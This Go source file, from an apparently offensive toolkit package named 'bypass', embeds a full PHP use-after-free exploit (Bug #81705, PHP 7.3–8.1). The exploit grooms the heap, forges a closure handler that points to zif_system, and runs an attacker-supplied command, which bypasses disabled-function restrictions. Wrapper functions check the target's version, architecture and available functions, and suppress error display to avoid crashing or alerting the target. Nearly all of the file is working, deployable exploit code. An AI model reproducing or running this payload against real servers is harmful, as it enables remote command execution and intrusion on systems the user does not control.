package bypass

import "strings"

// concatUAFTemplate 是 mm0r1 的字符串拼接 UAF 利用（Bug #81705）：
// 用 set_error_handler + 数组/字符串扩容制造已释放的 HashTable 字符串，
// 再伪造 Helper 的 Closure handler 为 zif_system 执行命令。
// 影响：PHP 7.3 ~ 8.1（8.2 的模块 API 与 PoC 不匹配；Bug #81705 在 8.3 修复）。
// 外层 BuildPayloadWith 已把命令解到 $c。
const concatUAFTemplate = `class Helper { public $a, $b, $c; }
class Pwn {
    const LOGGING = false;
    const CHUNK_DATA_SIZE = 0x60;
    const CHUNK_SIZE = ZEND_DEBUG_BUILD ? self::CHUNK_DATA_SIZE + 0x20 : self::CHUNK_DATA_SIZE;
    const STRING_SIZE = self::CHUNK_DATA_SIZE - 0x18 - 1;

    const HT_SIZE = 0x118;
    const HT_STRING_SIZE = self::HT_SIZE - 0x18 - 1;

    public function __construct($cmd) {
        for($i = 0; $i < 10; $i++) {
            $groom[] = self::alloc(self::STRING_SIZE);
            $groom[] = self::alloc(self::HT_STRING_SIZE);
        }

        $concat_str_addr = self::str2ptr($this->heap_leak(), 16);
        $fill = self::alloc(self::STRING_SIZE);

        $this->abc = self::alloc(self::STRING_SIZE);
        $abc_addr = $concat_str_addr + self::CHUNK_SIZE;
        self::log("abc @ 0x%x", $abc_addr);

        $this->free($abc_addr);
        $this->helper = new Helper;
        if(strlen($this->abc) < 0x1337) {
            echo 'ASPARTAME_CONCAT_FAIL';
            return;
        }

        $this->helper->a = "leet";
        $this->helper->b = function($x) {};
        $this->helper->c = 0xfeedface;

        $helper_handlers = $this->rel_read(0);
        self::log("helper handlers @ 0x%x", $helper_handlers);

        $closure_addr = $this->rel_read(0x20);
        self::log("real closure @ 0x%x", $closure_addr);

        $closure_ce = $this->read($closure_addr + 0x10);
        self::log("closure class_entry @ 0x%x", $closure_ce);

        $basic_funcs = $this->get_basic_funcs($closure_ce);
        self::log("basic_functions @ 0x%x", $basic_funcs);

        $zif_system = $this->get_system($basic_funcs);
        self::log("zif_system @ 0x%x", $zif_system);

        $fake_closure_off = 0x70;
        for($i = 0; $i < 0x138; $i += 8) {
            $this->rel_write($fake_closure_off + $i, $this->read($closure_addr + $i));
        }
        $this->rel_write($fake_closure_off + 0x38, 1, 4);
        $handler_offset = PHP_MAJOR_VERSION === 8 ? 0x70 : 0x68;
        $this->rel_write($fake_closure_off + $handler_offset, $zif_system);

        $fake_closure_addr = $abc_addr + $fake_closure_off + 0x18;
        self::log("fake closure @ 0x%x", $fake_closure_addr);

        $this->rel_write(0x20, $fake_closure_addr);
        ($this->helper->b)($cmd);

        $this->rel_write(0x20, $closure_addr);
        unset($this->helper->b);
    }

    private function heap_leak() {
        $arr = [[], []];
        set_error_handler(function() use (&$arr, &$buf) {
            $arr = 1;
            $buf = str_repeat("\x00", self::HT_STRING_SIZE);
        });
        $arr[1] .= self::alloc(self::STRING_SIZE - strlen("Array"));
        return $buf;
    }

    private function free($addr) {
        $payload = pack("Q*", 0xdeadbeef, 0xcafebabe, $addr);
        $payload .= str_repeat("A", self::HT_STRING_SIZE - strlen($payload));

        $arr = [[], []];
        set_error_handler(function() use (&$arr, &$buf, &$payload) {
            $arr = 1;
            $buf = str_repeat($payload, 1);
        });
        $arr[1] .= "x";
    }

    private function rel_read($offset) {
        return self::str2ptr($this->abc, $offset);
    }

    private function rel_write($offset, $value, $n = 8) {
        for ($i = 0; $i < $n; $i++) {
            $this->abc[$offset + $i] = chr($value & 0xff);
            $value >>= 8;
        }
    }

    private function read($addr, $n = 8) {
        $this->rel_write(0x10, $addr - 0x10);
        $value = strlen($this->helper->a);
        if($n !== 8) { $value &= (1 << ($n << 3)) - 1; }
        return $value;
    }

    private function get_system($basic_funcs) {
        $addr = $basic_funcs;
        do {
            $f_entry = $this->read($addr);
            $f_name = $this->read($f_entry, 6);
            if($f_name === 0x6d6574737973) {
                return $this->read($addr + 8);
            }
            $addr += 0x20;
        } while($f_entry !== 0);
    }

    private function get_basic_funcs($addr) {
        while(true) {
            $addr -= 0x10;
            if($this->read($addr, 4) === 0xA8 &&
                in_array($this->read($addr + 4, 4),
                    [20180731, 20190902, 20200930, 20210902])) {
                $module_name_addr = $this->read($addr + 0x20);
                $module_name = $this->read($module_name_addr);
                if($module_name === 0x647261646e617473) {
                    self::log("standard module @ 0x%x", $addr);
                    return $this->read($addr + 0x28);
                }
            }
        }
    }

    private function log($format, $val = "") {
        if(self::LOGGING) {
            printf("{$format}\n", $val);
        }
    }

    static function alloc($size) {
        return str_shuffle(str_repeat("A", $size));
    }

    static function str2ptr($str, $p = 0, $n = 8) {
        $address = 0;
        for($j = $n - 1; $j >= 0; $j--) {
            $address <<= 8;
            $address |= ord($str[$p + $j]);
        }
        return $address;
    }
}

new Pwn($c);`

// concatUAFPayload 生成字符串拼接 UAF payload。外层已声明 __asp_f 守卫并把命令解到 $c，
// 这里先做版本/架构/依赖检查，任一不满足时回显 NO_CONCAT_*，避免把目标打崩。
func concatUAFPayload() string {
	return "if(PHP_VERSION_ID<70300||PHP_VERSION_ID>=80200){echo 'NO_CONCAT_VER';exit;}" +
		"if(PHP_INT_SIZE!==8){echo 'NO_CONCAT_ARCH';exit;}" +
		"if(!__asp_f('set_error_handler')||!__asp_f('pack')||!__asp_f('str_shuffle')||!__asp_f('str_repeat')){echo 'NO_CONCAT_FN';exit;}" +
		"if(!__asp_f('strlen')||!__asp_f('chr')||!__asp_f('ord')||!__asp_f('in_array')){echo 'NO_CONCAT_FN';exit;}" +
		"if(__asp_f('error_reporting')){@error_reporting(0);}" +
		"if(__asp_f('ini_set')){@ini_set('display_errors','0');}" +
		strings.TrimSpace(concatUAFTemplate)
}

// concatUAFVersionReason 返回字符串拼接 UAF 的版本不满足原因；空串表示在影响范围内。
func concatUAFVersionReason(raw string) string {
	v := strings.TrimSpace(raw)
	if v == "" {
		return "未获取到 PHP 版本，无法确认是否在字符串拼接 UAF 影响范围（7.3 ~ 8.1）"
	}
	if VersionLessThan(v, "7.3") || !VersionLessThan(v, "8.2") {
		return "字符串拼接 UAF 仅支持 PHP 7.3 ~ 8.1（当前 PHP " + v + "）"
	}
	return ""
}
